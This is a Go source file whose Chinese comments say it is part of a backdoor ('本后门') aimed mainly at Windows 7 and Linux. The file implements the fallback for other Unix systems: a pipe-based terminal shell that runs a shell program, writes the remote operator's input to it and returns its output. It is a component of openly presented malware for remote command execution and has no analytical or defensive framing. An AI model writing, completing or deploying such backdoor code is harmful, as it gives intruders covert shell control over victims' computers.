//go:build !windows && !linux

package main

import (
	"errors"
	"fmt"
	"io"
	"os/exec"
	"sync"
)

// 其它类 Unix（darwin 等）的终端 shell：管道形态。
//
// 本后门的正式目标是 Windows（Win7）与 Linux；其它平台只保证可编译、
// 基本可用：没有 PTY，shell 不回显输入、也没有行编辑，适合「下发命令行」，
// 不适合交互式使用。
type pipeTerminalShell struct {
	cmd    *exec.Cmd
	stdin  io.WriteCloser
	stdout io.ReadCloser
	mu     sync.Mutex
	closed bool
}

// newTerminalShell 拉起终端程序并接管 stdin/stdout。
func newTerminalShell(execPath string) (terminalShell, error) {
	cmd := exec.Command(execPath)
	stdin, err := cmd.StdinPipe()
	if err != nil {
		return nil, fmt.Errorf("获取标准输入失败：%w", err)
	}
	stdout, err := cmd.StdoutPipe()
	if err != nil {
		return nil, fmt.Errorf("获取标准输出失败：%w", err)
	}
	if err := cmd.Start(); err != nil {
		return nil, fmt.Errorf("启动终端程序失败：%w", err)
	}
	return &pipeTerminalShell{cmd: cmd, stdin: stdin, stdout: stdout}, nil
}

// WriteInput 把操作员输入原样写入 stdin。
func (s *pipeTerminalShell) WriteInput(plain string) error {
	s.mu.Lock()
	closed := s.closed
	s.mu.Unlock()
	if closed {
		return errors.New("终端已关闭")
	}
	_, err := s.stdin.Write([]byte(plain))
	return err
}

// Output 读一段 shell 输出。
func (s *pipeTerminalShell) Output() ([]byte, error) {
	buf := make([]byte, 4096)
	n, err := s.stdout.Read(buf)
	if n == 0 {
		if err == nil {
			return nil, nil
		}
		return nil, err
	}
	return buf[:n], nil
}

// EchoInput 表示由 shell 自己决定（管道形态不额外回显）。
func (s *pipeTerminalShell) EchoInput() bool { return false }

// SupportsResize 表示不支持窗口尺寸调整。
func (s *pipeTerminalShell) SupportsResize() bool { return false }

// Resize 是空实现。
func (s *pipeTerminalShell) Resize(int, int) bool { return false }

// Close 结束终端程序。
func (s *pipeTerminalShell) Close() {
	s.mu.Lock()
	if s.closed {
		s.mu.Unlock()
		return
	}
	s.closed = true
	s.mu.Unlock()
	if s.cmd.Process != nil {
		_ = s.cmd.Process.Kill()
	}
	_ = s.stdin.Close()
	_ = s.stdout.Close()
	go func() { _ = s.cmd.Wait() }()
}
